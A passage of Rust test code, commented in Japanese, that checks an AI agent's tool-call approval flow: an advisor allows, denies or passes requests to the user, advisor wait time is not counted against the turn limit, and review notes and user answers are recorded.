            Some(serde_json::json!({"command": "ls"}))
        );
    }
    // 断られたら札は残らない。
    let deny = Scripted::new(Advice::Deny("no".into()));
    let (req, approvals, tx, _rx) = child_turn(&deny, limit(Rule::Allow));
    assert!(
        !claude::claude_decision(&req, &tx, "c2", "mcp__kotoyose__start_command", &input)
            .await
            .unwrap()
            .allowed()
    );
    assert_eq!(approvals.take_command("make test", Some("sub")), None);
}

/// 助言者を待つ間は、turn の時間の上限を消費しない (承認の待機と同じ扱い)。
#[tokio::test(start_paused = true)]
async fn waiting_for_the_advisor_does_not_spend_the_turn_time_limit() {
    let advisor = Scripted::slow(Advice::Allow("fine".into()), Duration::from_secs(20));
    let (req, approvals, tx, _rx) = child_turn(&advisor, limit(Rule::Allow));
    let input = some_input();
    let work = permission_decision(
        &req,
        &tx,
        "id",
        "tool",
        "execute",
        ToolInput::new(Some(&input)),
    );
    // 実行時間の上限は 10 秒。助言者に 20 秒かかっても、上限に当たらない。
    let decision = run_with_turn_deadline(work, Duration::from_secs(10), Some(&approvals))
        .await
        .expect("advice time is not counted")
        .unwrap();
    assert_eq!(decision, ToolDecision::Allow);
    assert_eq!(approvals.waiting_total(), Duration::from_secs(20));

    // 助言者が遅すぎて、`max_wait` (30 秒) + 余白 (5 秒) で切れても、その間は同じく数えず、答えは Pass (利用者へ)。
    let slow = Scripted::slow(Advice::Allow("never".into()), Duration::from_secs(3600));
    let (req, approvals, tx, mut rx) = child_turn(&slow, limit(Rule::Allow));
    let work = permission_decision(
        &req,
        &tx,
        "id",
        "tool",
        "execute",
        ToolInput::new(Some(&input)),
    );
    let decision = run_with_turn_deadline(work, Duration::from_secs(10), Some(&approvals))
        .await
        .expect("a timed out advice is not counted either")
        .unwrap();
    // 助言者の 35 秒 + 利用者への要求 (5 秒で拒否)。
    assert_eq!(decision, ToolDecision::Deny { message: None });
    assert!(matches!(
        rx.try_recv(),
        Ok(TurnEvent::PermissionRequest { .. })
    ));
    assert_eq!(approvals.waiting_total(), Duration::from_secs(40));
}

/// 注記と利用者の答えを覚える助言者。決めずに利用者へ回す (`Pass`)。
struct Noting {
    advice: Advice,
    notes: Mutex<Vec<(String, UserAnswer)>>,
}

impl Noting {
    fn new(advice: Advice) -> Arc<Self> {
        Arc::new(Self {
            advice,
            notes: Mutex::default(),
        })
    }

    fn answers(&self) -> Vec<(String, UserAnswer)> {
        self.notes.lock().unwrap().clone()
    }
}

#[async_trait]
impl ApprovalAdvisor for Noting {
    fn max_wait(&self) -> Duration {
        Duration::from_secs(1)
    }

    async fn advise(&self, _req: &AdviceRequest) -> Advice {
        self.advice.clone()
    }

    fn review_notes(&self, req: &AdviceRequest, _outcome: &AdviceOutcome) -> Vec<ApprovalNote> {
        vec![
            ApprovalNote {
                stage: "judge".into(),
                outcome: NoteOutcome::Unsure,
                text: format!("unsure about {}", req.title),
            },
            ApprovalNote {
                stage: "parent".into(),
                outcome: NoteOutcome::NoAnswer,
                text: "no answer".into(),
            },
        ]
    }

    fn record_user(&self, req: &AdviceRequest, answer: UserAnswer) {
        self.notes
            .lock()
            .unwrap()
            .push((req.tool_call_id.clone(), answer));
    }
}

/// `noting_turn` と同じで、答える側が使う登録簿も返す。
fn noting_turn_with_registry(advisor: &Arc<Noting>) -> (Turn, Arc<crate::ApprovalRegistry>) {
    let registry = Arc::new(crate::ApprovalRegistry::default());
    let approvals = Arc::new(
        TurnApprovals::with_timeout(registry.clone(), "owner", Duration::from_secs(5))
            .with_advisory(Advisory::new(
                advisor.clone(),
                limit(Rule::Allow),
                "build the thing",
            )),
    );
    let req = request(
        TurnApproval::Policy(ApprovalPolicy::preset(PresetId::AskAll)),
        Some(approvals.clone()),
    );
    let (tx, rx) = mpsc::channel(8);
    ((req, approvals, tx, rx), registry)
}

fn noting_turn(advisor: &Arc<Noting>) -> Turn {
    noting_turn_with_registry(advisor).0
}

/// 決めずに利用者へ回した要求の表示に、前の段の注記が付く。利用者の答えは助言者へ知らされる。
#[tokio::test(start_paused = true)]
async fn a_request_sent_to_the_user_carries_the_notes_and_the_users_answer_is_recorded() {
    for (decision, expected) in [
        (Some(ApprovalDecision::AllowOnce), UserAnswer::Allow),
        (
            Some(ApprovalDecision::AllowForSession),
            UserAnswer::AllowForSession,
        ),
        (Some(ApprovalDecision::RejectOnce), UserAnswer::Deny),
        // 答えが来ない (承認の待機が切れる) と、拒否になる。
        (None, UserAnswer::TimedOut),
    ] {
        let advisor = Noting::new(Advice::Pass);
        let ((req, _, tx, mut rx), registry) = noting_turn_with_registry(&advisor);
        let input = some_input();
        let ask = permission_decision(
            &req,
            &tx,
            "id",
            "Bash: make",
            "execute",
            ToolInput::new(Some(&input)),
        );
        let answering = async {
            let Some(TurnEvent::PermissionRequest {
                request_id, review, ..
            }) = rx.recv().await
            else {
                panic!("the request went to the user");
            };
            let notes: Vec<_> = review
                .iter()
                .map(|note| (note.stage.as_str(), note.text.as_str()))
                .collect();
            assert_eq!(
                notes,
                [
                    ("judge", "unsure about Bash: make"),
                    ("parent", "no answer")
                ]
            );
            if let Some(decision) = decision {
                assert!(registry.decide("owner", &request_id, decision));
            }
        };
        let (decided, ()) = tokio::join!(ask, answering);
        assert_eq!(
            decided.unwrap().allowed(),
            matches!(
                decision,
                Some(ApprovalDecision::AllowOnce | ApprovalDecision::AllowForSession)
            )
        );
        assert_eq!(
            advisor.answers(),
            [("id".to_owned(), expected)],
            "{decision:?}"
        );
    }
}

/// 助言者が許す・断ると決めた要求は、利用者へ出ない。注記も、利用者の答えの記録も無い。
#[tokio::test(start_paused = true)]
async fn a_decided_request_has_no_notes_and_no_user_answer() {
    for advice in [Advice::Allow("ok".into()), Advice::Deny("no".into())] {
        let advisor = Noting::new(advice);
        let (req, _, tx, mut rx) = noting_turn(&advisor);
        let decision = permission_decision(
            &req,
            &tx,
            "id",
            "tool",
            "edit",
            ToolInput::new(Some(&some_input())),
        )
        .await
        .unwrap();
        assert!(rx.try_recv().is_err());
        let _ = decision;
        assert!(advisor.answers().is_empty());
    }
}

/// 助言者が付いていない turn の承認は、これまでどおり (注記なし)。
#[tokio::test(start_paused = true)]
async fn a_turn_without_an_advisor_asks_without_notes() {
    let approvals = Arc::new(TurnApprovals::with_timeout(
        Arc::new(crate::ApprovalRegistry::default()),
        "owner",
        Duration::from_secs(5),
    ));
    let req = request(
        TurnApproval::Policy(ApprovalPolicy::preset(PresetId::AskAll)),
        Some(approvals),
    );
    let (tx, mut rx) = mpsc::channel(8);
    let decision = permission_decision(
        &req,
        &tx,
        "id",
        "tool",
        "execute",
        ToolInput::new(Some(&some_input())),
    )
    .await
    .unwrap();
    assert!(!decision.allowed());
    let Some(TurnEvent::PermissionRequest { review, .. }) = rx.recv().await else {
        panic!("the request went to the user");
    };
    assert!(review.is_empty());
}
